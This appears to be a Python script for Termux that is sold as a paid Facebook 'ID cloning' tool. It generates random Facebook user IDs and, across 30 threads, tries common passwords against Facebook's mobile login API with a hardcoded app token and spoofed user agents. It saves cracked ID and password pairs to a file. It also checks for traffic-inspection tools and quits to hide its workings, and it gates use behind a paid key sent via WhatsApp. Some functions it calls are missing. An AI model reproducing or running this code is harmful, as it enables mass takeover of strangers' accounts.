global loop
import os
import re
import time
import uuid
import hashlib
import random
import string
import requests
import sys
import json
import urllib
from bs4 import BeautifulSoup
from random import randint as rr
from concurrent.futures import ThreadPoolExecutor as tred
from os import system
from datetime import datetime

try:
    os.system('clear')
    
  #  print(' [38;5;46mHAFEZ-ALI SERVER LOADING....')
  #  os.system('espeak -a 300 \" HAFEZ-ALI SERVER LOADING\"')
    #os.system('pip uninstall requests chardet urllib3 idna certifi -y;pip install chardet urllib3 idna certifi requests')
   #  os.system('pip install httpx')
  #  os.system('pip install beautifulsoup4')
    print('loading Modules ...\n')
    modules = ['requests', 'urllib3', 'mechanize', 'rich']
    for module in modules:
        try:
            __import__(module)
        except ImportError:
            os.system(f'pip install {module}')
except ImportError:
    pass

try:
    from requests.exceptions import ConnectionError
    from requests import api, models, sessions
    
    api_body = open(api.__file__, 'r').read()
    models_body = open(models.__file__, 'r').read()
    session_body = open(sessions.__file__, 'r').read()
    word_list = ['print', 'lambda', 'zlib.decompress']
    for word in word_list:
        if word in api_body or word in models_body or word in session_body:
            exit()
except:
    pass

class sec:
    def __init__(self):
        paths = ['/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/sessions.py', '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/api.py', '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/models.py']
        for path in paths:
            if os.path.exists(path) and 'print' in open(path, 'r').read():
                self.fuck()
        if os.path.exists('/storage/emulated/0/x8zs/app_icon/com.guoshi.httpcanary.png') or os.path.exists('/storage/emulated/0/Android/data/com.guoshi.httpcanary'):
            self.fuck()
        return None

    def fuck(self):
        print(' [1;32m Congratulations ! ')
        self.linex()
        exit()

    def linex(self):
        print(f'    {W}--------------------------------------------')

method = []
oks = []
cps = []
loop = 0
user = []
X = '[1;37m'
rad = '[38;5;196m'
G = '[38;5;46m'
Y = '[38;5;220m'
PP = '[38;5;203m'
RR = '[38;5;196m'
GS = '[38;5;40m'
W = '[1;37m'

def windows():
    aV = str(random.choice(range(10, 20)))
    A = f'Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}'
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
    D = f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.{str(random.choice(range(1, 7120)))}.0 Safari/537.36'
    return random.choice([A, B, C, D])

def wind():
    aV = str(random.choice(range(10, 20)))
    A = f'Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}'
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
    latest_build = random.randint(6000, 7000)
    latest_patch = random.randint(100, 200)
    D = f"Mozilla/5.0 (Windows NT {random.choice(['10.0', '11.0'])}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{latest_build}.{latest_patch} Safari/537.36"
    return random.choice([A, B, C, D])

def wind2():
    aV = str(random.choice(range(10, 20)))
    A = f'Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}'
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
    latest_build = random.randint(6000, 7200)
    latest_patch = random.randint(100, 200)
    D = f"Mozilla/5.0 (Windows NT {random.choice(['10.0', '11.0'])}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{latest_build}.{latest_patch} Safari/537.36"
    return random.choice([A, B, C, D])

def ____banner____():
    if 'win' in sys.platform:
        os.system('cls')
    else:
        os.system('clear')
    print("""\033[1;97m████ ████     ████  █████ █████ █   █  ███  █   █ 
█     █   █    █   █ █        █  █   █ █   █ ██  █ 
 ███  ████     ████  ████    █   █ █ █ █████ █ █ █ 
    █ █  █     █  █  █      █    ██ ██ █   █ █  ██ 
████  █   █    █   █ █████ █████ █   █ █   █ █   █ 
\033[1;31m[\033[1;32m=\033[1;31m] \033[38;5;46mDeveloper \033[1;31m— \033[38;5;46mSR REZWAN
\033[1;31m[\033[1;32m=\033[1;31m] \033[38;5;46mTelegram/Whatsapp  \033[1;31m— \033[38;5;46mSR TECH & SHORTS
\033[1;31m[\033[1;32m=\033[1;31m] \033[38;5;46mVersion   \033[1;31m— \033[38;5;46m00.10
\033[1;31m[\033[1;32m=\033[1;31m] \033[38;5;46mTools     \033[1;31m— \033[38;5;46mOLD
\033[1;31m[\033[1;32m=\033[1;31m] \033[38;5;46mType      \033[1;31m— \033[38;5;46mPERSONAL
\033[38;5;50m\033[38;5;254m─────────────────────────────────────────────
\033[1;92m⊰᯽⊱┈──╌──────╌──╌╌──╌───╌❊╌──╌──╌────╌────╌─╌──┈⊰᯽⊱
\033[1;91m[\033[1;92m√\033[1;91m]\033[1;92m ASSALAMU ALAIKUM
\033[1;92m⊰᯽⊱┈──╌──────╌──╌╌──╌───╌❊╌──╌──╌────╌────╌─╌──┈⊰᯽⊱
\033[1;91m[\033[1;92m√\033[1;91m]\033[1;92m SR REZWAN 👨‍💻
\033[1;92m⊰᯽⊱┈──╌──────╌──╌╌──╌───╌❊╌──╌──╌────╌────╌─╌──┈⊰᯽⊱\033[0m""")

def creationyear(uid):
    uid = str(uid)

    if len(uid) == 15:
        if uid[:10] == '1000000000':
            SR_REZWAN = '2009'
            return SR_REZWAN

        if uid[:9] == '100000000':
            SR_REZWAN = '2009'
            return SR_REZWAN

        if uid[:8] == '10000000':
            SR_REZWAN = '2009'
            return SR_REZWAN

        if uid[:7] in ['1000000', '1000001', '1000002',
                       '1000003', '1000004', '1000005']:
            SR_REZWAN = '2009'
            return SR_REZWAN

        if uid[:7] in ['1000006', '1000007',
                       '1000008', '1000009']:
            SR_REZWAN = '2010'
            return SR_REZWAN

        if uid[:6] == '100001':
            SR_REZWAN = '2010'
            return SR_REZWAN

        if uid[:6] in ['100002', '100003']:
            SR_REZWAN = '2011'
            return SR_REZWAN

        if uid[:6] == '100004':
            SR_REZWAN = '2012'
            return SR_REZWAN

        if uid[:6] in ['100005', '100006']:
            SR_REZWAN = '2013'
            return SR_REZWAN

        if uid[:6] in ['100007', '100008']:
            SR_REZWAN = '2014'
            return SR_REZWAN

        if uid[:6] == '100009':
            SR_REZWAN = '2015'
            return SR_REZWAN

        if uid[:5] == '10001':
            SR_REZWAN = '2016'
            return SR_REZWAN

        if uid[:5] == '10002':
            SR_REZWAN = '2017'
            return SR_REZWAN

        if uid[:5] == '10003':
            SR_REZWAN = '2018'
            return SR_REZWAN

        if uid[:5] == '10004':
            SR_REZWAN = '2019'
            return SR_REZWAN

        if uid[:5] == '10005':
            SR_REZWAN = '2020'
            return SR_REZWAN

        if uid[:5] == '10006':
            SR_REZWAN = '2021'
            return SR_REZWAN

        if uid[:5] == '10009':
            SR_REZWAN = '2023'
            return SR_REZWAN

        if uid[:5] in ['10007', '10008']:
            SR_REZWAN = '2022'
            return SR_REZWAN

        return ''

    if len(uid) in [9, 10]:
        return '2008'

    if len(uid) == 8:
        return '2007'

    if len(uid) == 7:
        return '2006'

    if len(uid) == 14:
        if uid[:2] == '61':
            return '2024'
        return ''

    return ''


def clear():
    os.system('clear')

def linex():
    print('[38;5;48m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')

def main():
    ____banner____()
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mOLD CLONE')
    linex()
    __Jihad__ = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE  {W}: {Y}')
    if __Jihad__ in ['A', 'a', '01', '1']:
        old_clone()
    else:
        print(f'\n    {rad}CHOOSE VALID OPTION... ')
        time.sleep(2)
        main()

def old_clone():
    ____banner____()
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mAll series')
    linex()
    print('       [38;5;196m([1;37mB[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m100003/4 series')
    linex()
    print('       [38;5;196m([1;37mC[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m2009 series')
    linex()
    _input = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE  {W}: {Y}')
    if _input in ['A', 'a', '01', '1']:
        old_One()
    elif _input in ['B', 'b', '02', '2']:
        old_Tow()
    elif _input in ['C', 'c', '03', '3']:
        old_Tree()
    else:
        print(f'\n[×]{rad} Choose Value Option... ')
        main()

def old_One():
    user = []
    ____banner____()
    print('       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mOLD CODE[38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m 2010-2014')
    ask = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mSELECT {Y}:{G} ')
    linex()
    ____banner____()
    print('       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mEXAMPLE[38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m20000 / 30000 / 99999')
    limit = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mSELECT {Y}:{G} ')
    linex()
    star = '10000'
    for _ in range(int(limit)):
        data = str(random.choice(range(1000000000, 1999999999 if ask == '1' else 4999999999)))
        user.append(data)
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMETHOD 1')
    print('       [38;5;196m([1;37mB[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMethod 2')
    linex()
    meth = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'       [38;5;196m([1;37m[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}')
        print(f'       [38;5;196m([1;37m[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for mal in user:
            uid = star + mal
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'    {rad}[!] INVALID METHOD SELECTED')
                return

def old_Tow():
    user = []
    ____banner____()
    print(f'        [666([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mOld code {Y}:{G} 2010-2014')
    ask = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mSelect {Y}:{G} ')
    linex()
    ____banner____()
    print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mExample {Y}:{G} 20000 / 30000 / 99999')
    limit = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m Select {Y}:{G} ')
    linex()
    prefixes = ['100003', '100004']
    for _ in range(int(limit)):
        prefix = random.choice(prefixes)
        suffix = ''.join(random.choices('0123456789', k=9))
        uid = prefix + suffix
        user.append(uid)
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMethod A')
    print('       [38;5;196m([1;37mB[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mMethod B')
    linex()
    meth = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}')
        print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for uid in user:
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'    {rad}[!] INVALID METHOD SELECTED')
                return

def old_Tree():
    user = []
    ____banner____()
    print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mOLD CODE {Y}:{G} 2009-2010')
    ask = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mSELECT {Y}:{G} ')
    linex()
    ____banner____()
    print(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mEXAMPLE {Y}:{G} 20000 / 30000 / 99999')
    limit = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mTOTAL ID COUNT {Y}:{G} ')
    linex()
    prefix = '1000002'
    for _ in range(int(limit)):
        suffix = ''.join(random.choices('0123456789', k=8))
        uid = prefix + suffix
        user.append(uid)
    print('       [38;5;196m([1;37mA[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m Method A')
#    print('       [38;5;196m([1;37mB[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46m Method B')
    linex()
    meth = input(f'       [38;5;196m([1;37m★[38;5;196m)[1;37m>[38;5;196m×[1;37m<[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'       [38;5;196m([1;37m[38;5;196m)[1;37m[38;5;196m[1;37m[1;37mTOTAL ID FROM CRACK {Y}: {G}{limit}{W}')
        print(f'       [38;5;196m([1;37m[38;5;196m)[1;37m[38;5;196m[1;37m[1;37mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for uid in user:
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'    {rad}[!] INVALID METHOD SELECTED')
                return

def login_1(uid):
    global loop
    session = requests.session()
    try:
        sys.stdout.write(f'\r\r[1;37m>[38;5;196m×[1;37m<[38;5;196m([1;37mSR_REZWAN)[1;37m[38;5;196m×[1;37m[38;5;196m([38;5;192m{loop}[38;5;196m)[1;37m[38;5;196m×[1;37m[38;5;196m([1;37mOK[38;5;196m)[1;37m[38;5;196m×[1;37m[38;5;196m([38;5;192m{len(oks)}[38;5;196m)')
        sys.stdout.flush()
        for pw in ['123456789', '123456', '1234567', '12345678', '1234567890','123123','000000','11111','415041']:
            data = {'adid': str(uuid.uuid4()), 'format': 'json', 'device_id': str(uuid.uuid4()), 'cpl': 'true', 'family_device_id': str(uuid.uuid4()), 'credentials_type': 'device_based_login_password', 'error_detail_type': 'button_with_disabled', 'source': 'device_based_login', 'email': str(uid), 'password': str(pw), 'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32', 'generate_session_cookies': '1', 'meta_inf_fbmeta': '', 'advertiser_id': str(uuid.uuid4()), 'currently_logged_in_userid': '0', 'locale': 'en_US', 'client_country_code': 'US'}
            data.update({'method': 'auth.login', 'fb_api_req_friendly_name': 'authenticate', 'fb_api_caller_class': 'com.facebook.account.login.protocol.Fb4aAuthHandler', 'api_key': '882a8490361da98702bf97a021ddc14d'})
            headers = {'User-Agent': wind(), 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'graph.facebook.com', 'X-FB-Net-HNI': '25227', 'X-FB-SIM-HNI': '29752', 'X-FB-Connection-Type': 'MOBILE.LTE', 'X-Tigon-Is-Retry': 'False', 'x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;', 'x-fb-device-group': '5120', 'X-FB-Friendly-Name': 'ViewerReactionsMutation', 'X-FB-Request-Analytics-Tags': 'graphservice', 'X-FB-HTTP-Engine': 'Liger', 'X-FB-Client-IP': 'True', 'X-FB-Server-Cluster': 'True', 'x-fb-connection-token': 'd29d67d37eca387482a8a5b740f84f62'}
            res = session.post('https://b-graph.facebook.com/auth/login', data=data, headers=headers, allow_redirects=False).json()
            if 'session_key' in res:
                print(f'\r\r[1;37m[38;5;196m[1;37m[38;5;196m([1;37mSR_REZWAN[38;5;196m) [1;97m• [38;5;46m{uid} [1;97m• [38;5;46m{pw} [1;97m• [1;37m{creationyear(uid)}')
                open('/sdcard/SR_REZWAN_ok_id.txt', 'a').write(uid + '|' + pw + '\n')
                oks.append(uid)
                return
            if 'www.facebook.com' in res.get('error', {}).get('message', ''):
                print(f'\r\r[1;37m[38;5;196m[1;37m[38;5;196m([1;37mSR_REZWAN[38;5;196m) [1;97m• [38;5;46m{uid} [1;97m• [38;5;46m{pw} [1;97m• [38;5;45m{creationyear(uid)}')
                open('/sdcard/SR_REZWAN_ok_id.txt', 'a').write(uid + '|' + pw + '\n')
                oks.append(uid)
                return
    except Exception:
        pass
    loop += 1
    
    
def meyexudi():
  os.system('clear')
  ____banner____()
  
  uuid = "Sr"+str(os.getuid())+"rez"+str(os.getuid())+"wan"
  id = ''.join(uuid)
  try:
    httpCaht = requests.get(f"https://raw.githubusercontent.com/rijusrtech/Approval/refs/heads/main/Approval").text
    if id in httpCaht:
      msg = str(os.geteuid())
      print()
      pass
    else:
      print(" \033[32;1m[+] Your Key : "+id)
      print(' \x1b[38;5;208m╔══[𝟷]💥  FREE-FIRE-TIK-TOK- ID CLONING')      
      print(' \x1b[1;98m║══[•]💥  ONLY ACTIVE ID CLONE 100%')
      print(' \x1b[1;93m║══[•]💥  CP ID WILL BE LOGIN 80%')
      print(' \x1b[1;97m║══[•]💥  WI-FI  AND DATA BOTH WORKING 100%')
      print(' \x1b[38;5;50m║══[•]💥  5 DAY 75 TAKA ')
      print(' \x1b[1;95m║══[•]💥  15 DAY 250 TAKA ')
      print(' \x1b[38;5;50m║══[•]💥  30 DAY 500 TAKA ')
      os.system('espeak -a 300 " Hello,   Sir,  Assalamualaikum,   I,   Am,    Robot,   of,   Sr,   Rezwan,    Please,   Send,   Your,   Key,"')
      print(" \x1b[0m║══[KEY]  : "+id)
      uname =input('\033[1;97m[\033[1;92m•\033[1;97m]\033[1;92m WHAT IS YOUR NAME \033[1;91m: \33[1;32m')
      input(' \033[1;30m╚══[•] IF U WANT TO BUY THEN PRESS ENTER ')
      tks = ('Hello%20Sir%20!%20Please%20Approve%20My%20Token%20The%20Token%20Is%20:%20'+id);os.system('am start https://wa.me/+8801793017644?text='+tks),approval()       
  except:
    sys.exit()
    ____banner____()
meyexudi()
main()